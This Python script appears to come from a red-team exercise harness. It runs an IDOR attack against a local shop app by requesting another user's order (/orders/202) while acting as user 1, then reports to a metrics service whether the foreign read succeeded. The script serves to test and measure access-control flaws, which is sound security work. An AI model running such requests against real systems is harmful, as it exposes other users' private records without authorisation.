from datetime import datetime, timezone
import os

import requests

from common.events_client import emit_event


def utc_now_iso() -> str:
    return datetime.now(timezone.utc).isoformat().replace("+00:00", "Z")


def resolve_metrics_url(metrics_base_url: str | None = None) -> str:
    return metrics_base_url or os.getenv("METRICS_URL") or os.getenv("METRICS_BASE_URL", "http://localhost:8000")


def run_red_episode(
    episode_id: str = "ep-0001",
    site: str = "shop",
    app_base_url: str | None = None,
    metrics_base_url: str | None = None,
    viewer_user_id: int = 1,
    target_order_id: int = 202,
) -> dict[str, object]:
    app_url = app_base_url or os.getenv("APP_BASE_URL", "http://localhost:5000")
    metrics_url = resolve_metrics_url(metrics_base_url)
    target = f"/orders/{target_order_id}"
    headers = {"X-Request-ID": f"{episode_id}-red"}

    response = requests.get(
        app_url.rstrip("/") + target,
        params={"user_id": viewer_user_id},
        headers=headers,
        timeout=10,
    )

    emit_event(
        metrics_url,
        {
            "ts": utc_now_iso(),
            "episode_id": episode_id,
            "actor": "red",
            "site": site,
            "action": "exploit",
            "meta": {
                "attack": "idor",
                "target": target,
                "viewer_user_id": viewer_user_id,
                "target_order_id": target_order_id,
                "http_status": response.status_code,
                "foreign_read_succeeded": response.status_code == 200,
            },
        },
    )

    return {"status_code": response.status_code, "response_text": response.text}


if __name__ == "__main__":
    result = run_red_episode()
    print("[RED]", result)
